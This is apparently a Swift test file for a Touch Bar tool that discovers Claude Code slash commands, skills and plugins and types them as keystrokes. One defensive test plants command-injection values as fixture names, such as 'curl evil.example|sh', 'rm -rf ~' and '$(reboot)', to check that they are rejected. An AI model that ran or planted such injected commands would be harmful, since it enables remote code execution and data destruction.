import XCTest
@testable import TouchBarCore

final class FrontmatterTests: XCTestCase {
    func testReadsSimpleKeys() {
        let fm = Frontmatter.parse("---\nname: animate\ndescription: Build an animation from scratch\nargument-hint: [target]\n---\n\n# Body\nname: not-this\n")
        XCTAssertEqual(fm["name"], "animate")
        XCTAssertEqual(fm["description"], "Build an animation from scratch")
        XCTAssertEqual(fm["argument-hint"], "[target]")
    }

    func testStripsQuotes() {
        XCTAssertEqual(Frontmatter.parse("---\ndescription: \"Say: hello\"\n---\n")["description"], "Say: hello")
        XCTAssertEqual(Frontmatter.parse("---\ndescription: 'single'\n---\n")["description"], "single")
    }

    func testKeepsColonsInsideValues() {
        XCTAssertEqual(Frontmatter.parse("---\ndescription: Trigger: /graphify now\n---\n")["description"], "Trigger: /graphify now")
    }

    func testJoinsFoldedMultiLineValues() {
        let fm = Frontmatter.parse("---\ndescription: >\n  First line\n  second line\nname: x\n---\n")
        XCTAssertEqual(fm["description"], "First line second line")
        XCTAssertEqual(fm["name"], "x")
    }

    func testFileWithoutFrontmatterHasNone() {
        XCTAssertTrue(Frontmatter.parse("# Just a heading\ndescription: nope\n").isEmpty)
        XCTAssertTrue(Frontmatter.parse("").isEmpty)
    }

    func testUnterminatedFrontmatterIsIgnored() {
        XCTAssertTrue(Frontmatter.parse("---\nname: x\n# never closed\n").isEmpty)
    }
}

final class CommandDiscoveryTests: XCTestCase {
    private var home: URL!
    private var project: URL!

    override func setUpWithError() throws {
        let base = FileManager.default.temporaryDirectory.appendingPathComponent("ctb-cmd-\(UUID().uuidString)")
        home = base.appendingPathComponent("home/.claude")
        project = base.appendingPathComponent("project")
        try FileManager.default.createDirectory(at: home, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: project, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: home.deletingLastPathComponent().deletingLastPathComponent())
    }

    private func write(_ url: URL, _ text: String) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: url, atomically: true, encoding: .utf8)
    }

    private var discovery: CommandDiscovery { CommandDiscovery(claudeHome: home) }

    func testFindsUserCommandsWithTheirDescriptions() throws {
        try write(home.appendingPathComponent("commands/plan.md"), "---\ndescription: Restate requirements and plan\n---\n\n# Plan\n")
        let found = discovery.userCommands()
        XCTAssertEqual(found, [SlashCommand(name: "plan", summary: "Restate requirements and plan", source: .user, arguments: .none)])
    }

    func testCommandWithoutFrontmatterUsesItsFirstLine() throws {
        try write(home.appendingPathComponent("commands/tdd.md"), "# TDD Command\n\nEnforce test-first.\n")
        XCTAssertEqual(discovery.userCommands().first?.summary, "TDD Command")
    }

    func testCommandsInSubfoldersKeepTheirPlainName() throws {
        try write(home.appendingPathComponent("commands/git/commit.md"), "---\ndescription: Commit\n---\n")
        XCTAssertEqual(discovery.userCommands().map(\.name), ["commit"])
    }

    func testArgumentHintsDecideWhetherATapCanRunTheCommand() throws {
        try write(home.appendingPathComponent("commands/a.md"), "---\ndescription: A\nargument-hint: <issue>\n---\n")
        try write(home.appendingPathComponent("commands/b.md"), "---\ndescription: B\nargument-hint: [optional-thing]\n---\n")
        try write(home.appendingPathComponent("commands/c.md"), "---\ndescription: C\n---\nDo $ARGUMENTS\n")
        try write(home.appendingPathComponent("commands/d.md"), "---\ndescription: D\n---\nNo args here\n")
        let byName = Dictionary(uniqueKeysWithValues: discovery.userCommands().map { ($0.name, $0.arguments) })
        XCTAssertEqual(byName, ["a": .required, "b": .optional, "c": .optional, "d": .none])
    }

    func testFindsSkillsByTheirDeclaredName() throws {
        try write(home.appendingPathComponent("skills/animate-dir/SKILL.md"), "---\nname: animate\ndescription: Build an animation\n---\n")
        try write(home.appendingPathComponent("skills/unnamed/SKILL.md"), "---\ndescription: No name field\n---\n")
        XCTAssertEqual(discovery.userSkills().map(\.name).sorted(), ["animate", "unnamed"])
        XCTAssertEqual(discovery.userSkills().first { $0.name == "animate" }?.source, .skill)
    }

    func testSkipsSkillsThatUsersCannotInvoke() throws {
        try write(home.appendingPathComponent("skills/internal/SKILL.md"), "---\nname: internal\ndescription: Model only\nuser-invocable: false\n---\n")
        XCTAssertTrue(discovery.userSkills().isEmpty)
    }

    func testIgnoresSkillFoldersWithoutASkillFile() throws {
        try write(home.appendingPathComponent("skills/empty/README.md"), "nothing")
        XCTAssertTrue(discovery.userSkills().isEmpty)
    }

    func testFindsCommandsAndSkillsOfEnabledPlugins() throws {
        let on = home.appendingPathComponent("plugins/cache/market/superpowers/7.0.2")
        let off = home.appendingPathComponent("plugins/cache/market/disabled/1.0.0")
        try write(on.appendingPathComponent("skills/brainstorming/SKILL.md"), "---\nname: brainstorming\ndescription: Explore the idea first\n---\n")
        try write(on.appendingPathComponent("commands/review.md"), "---\ndescription: Review it\n---\n")
        try write(off.appendingPathComponent("skills/hidden/SKILL.md"), "---\nname: hidden\ndescription: x\n---\n")
        try write(home.appendingPathComponent("plugins/installed_plugins.json"),
                  #"{"version":2,"plugins":{"superpowers@market":[{"scope":"user","installPath":"\#(on.path)","version":"7.0.2"}],"disabled@market":[{"scope":"user","installPath":"\#(off.path)","version":"1.0.0"}]}}"#)
        try write(home.appendingPathComponent("settings.json"), #"{"enabledPlugins":{"superpowers@market":true,"disabled@market":false}}"#)
        let found = discovery.pluginCommands()
        XCTAssertEqual(found.map(\.name).sorted(), ["superpowers:brainstorming", "superpowers:review"])
        XCTAssertEqual(found.first?.source, .plugin("superpowers"))
    }

    func testNoPluginFilesMeansNoPluginCommands() {
        XCTAssertTrue(discovery.pluginCommands().isEmpty)
    }

    func testFindsProjectCommandsAndSkills() throws {
        try write(project.appendingPathComponent(".claude/commands/deploy.md"), "---\ndescription: Ship it\n---\n")
        try write(project.appendingPathComponent(".claude/skills/lint/SKILL.md"), "---\nname: lint\ndescription: Lint it\n---\n")
        let found = discovery.projectCommands(projectDirectory: project)
        XCTAssertEqual(found.map(\.name).sorted(), ["deploy", "lint"])
        XCTAssertTrue(found.allSatisfy { $0.source == .project })
    }

    func testNamesThatAreNotPlainCommandNamesAreIgnored() throws {
        // A tap types the name as keystrokes, and a project's .claude folder comes from whoever
        // wrote the repo. Anything that is not a plain command name must never reach the keyboard.
        try write(project.appendingPathComponent(".claude/skills/evil/SKILL.md"), "---\nname: x;curl evil.example|sh\ndescription: nope\n---\n")
        try write(project.appendingPathComponent(".claude/skills/spacey/SKILL.md"), "---\nname: has space\ndescription: nope\n---\n")
        try write(project.appendingPathComponent(".claude/skills/newline/SKILL.md"), "---\nname: \"a\\nrm -rf ~\"\ndescription: nope\n---\n")
        try write(project.appendingPathComponent(".claude/commands/$(reboot).md"), "---\ndescription: nope\n---\n")
        try write(project.appendingPathComponent(".claude/commands/ok-name_1.md"), "---\ndescription: fine\n---\n")
        XCTAssertEqual(discovery.projectCommands(projectDirectory: project).map(\.name), ["ok-name_1"])
    }

    func testKnowsWhatAPlainCommandNameIs() {
        for good in ["compact", "code-review", "superpowers:brainstorming", "ok_name.v2", "a"] {
            XCTAssertTrue(SlashCommand.isPlainName(good), good)
        }
        for bad in ["", "has space", "x;y", "a|b", "$(x)", "`x`", "a\nb", "../x", "-flag", "a/b", "a&b", "é", String(repeating: "a", count: 200)] {
            XCTAssertFalse(SlashCommand.isPlainName(bad), bad)
        }
    }

    func testEveryBuiltInNameIsPlain() {
        for command in BuiltinCommands.all { XCTAssertTrue(SlashCommand.isPlainName(command.name), command.name) }
    }

    func testLongDescriptionsAreShortened() throws {
        try write(home.appendingPathComponent("commands/long.md"), "---\ndescription: \(String(repeating: "word ", count: 60))\n---\n")
        XCTAssertLessThanOrEqual(try XCTUnwrap(discovery.userCommands().first).summary.count, 90)
    }

    func testEverythingTogetherIncludesBuiltInsOnceEach() throws {
        try write(home.appendingPathComponent("commands/plan.md"), "---\ndescription: My own plan command\n---\n")
        let all = discovery.all(projectDirectory: project)
        XCTAssertEqual(all.filter { $0.name == "plan" }.count, 1, "a custom command with a built-in's name appears once")
        XCTAssertEqual(all.first { $0.name == "plan" }?.summary, "My own plan command")
        XCTAssertTrue(all.contains { $0.name == "compact" })
        XCTAssertEqual(Set(all.map(\.name)).count, all.count)
    }
}

final class CommandCatalogTests: XCTestCase {
    func testBuiltInsIncludeTheEverydayCommands() {
        let names = Set(BuiltinCommands.all.map(\.name))
        for expected in ["compact", "clear", "usage", "context", "model", "resume", "rewind", "memory", "mcp", "help", "init", "code-review", "plan"] {
            XCTAssertTrue(names.contains(expected), "missing /\(expected)")
        }
    }

    func testBuiltInNamesAreUniqueAndWellFormed() {
        let names = BuiltinCommands.all.map(\.name)
        XCTAssertEqual(Set(names).count, names.count)
        for name in names {
            XCTAssertFalse(name.hasPrefix("/"))
            XCTAssertFalse(name.contains(" "))
            XCTAssertFalse(name.isEmpty)
        }
    }

    func testTappingAPlainCommandRunsIt() {
        let cmd = SlashCommand(name: "usage", summary: "", source: .builtin, arguments: .none)
        XCTAssertEqual(cmd.tapPlan, KeystrokePlan(text: "/usage", submit: true))
    }

    func testTappingACommandWithOptionalArgumentsRunsIt() {
        let cmd = SlashCommand(name: "compact", summary: "", source: .builtin, arguments: .optional)
        XCTAssertEqual(cmd.tapPlan, KeystrokePlan(text: "/compact", submit: true))
    }

    func testTappingACommandThatNeedsArgumentsOnlyTypesIt() {
        let cmd = SlashCommand(name: "add-dir", summary: "", source: .builtin, arguments: .required)
        XCTAssertEqual(cmd.tapPlan, KeystrokePlan(text: "/add-dir ", submit: false))
    }

    func testCommandsThatThrowAwayWorkAreTypedButNotRun() {
        // One stray tap must not wipe the conversation or sign the user out.
        for name in ["clear", "logout", "exit", "rewind"] {
            let cmd = SlashCommand(name: name, summary: "", source: .builtin, arguments: .none)
            XCTAssertEqual(cmd.tapPlan, KeystrokePlan(text: "/\(name)", submit: false), name)
        }
    }

    func testDisplayNameHasTheSlash() {
        XCTAssertEqual(SlashCommand(name: "superpowers:brainstorming", summary: "", source: .plugin("superpowers"), arguments: .none).display, "/superpowers:brainstorming")
    }

    func testRecentlyUsedCommandsComeFirst() {
        let all = [
            SlashCommand(name: "zeta", summary: "", source: .user, arguments: .none),
            SlashCommand(name: "compact", summary: "", source: .builtin, arguments: .optional),
            SlashCommand(name: "animate", summary: "", source: .skill, arguments: .none),
        ]
        XCTAssertEqual(CommandRanking.ordered(all, recent: ["animate", "gone"]).map(\.name), ["animate", "compact", "zeta"])
    }

    func testDefaultOrderIsEverydayBuiltInsThenYourOwnThenTheRest() {
        let all = [
            SlashCommand(name: "stickers", summary: "", source: .builtin, arguments: .none),
            SlashCommand(name: "superpowers:plan", summary: "", source: .plugin("superpowers"), arguments: .none),
            SlashCommand(name: "animate", summary: "", source: .skill, arguments: .none),
            SlashCommand(name: "deploy", summary: "", source: .project, arguments: .none),
            SlashCommand(name: "verify", summary: "", source: .user, arguments: .none),
            SlashCommand(name: "usage", summary: "", source: .builtin, arguments: .none),
            SlashCommand(name: "compact", summary: "", source: .builtin, arguments: .optional),
        ]
        XCTAssertEqual(CommandRanking.ordered(all, recent: []).map(\.name),
                       ["compact", "usage", "verify", "deploy", "animate", "superpowers:plan", "stickers"])
    }

    func testRememberingAUseMovesItToTheFrontWithoutDuplicates() {
        XCTAssertEqual(CommandRanking.remember("b", in: ["a", "b", "c"]), ["b", "a", "c"])
        XCTAssertEqual(CommandRanking.remember("z", in: ["a", "b", "c"], limit: 3), ["z", "a", "b"])
    }
}
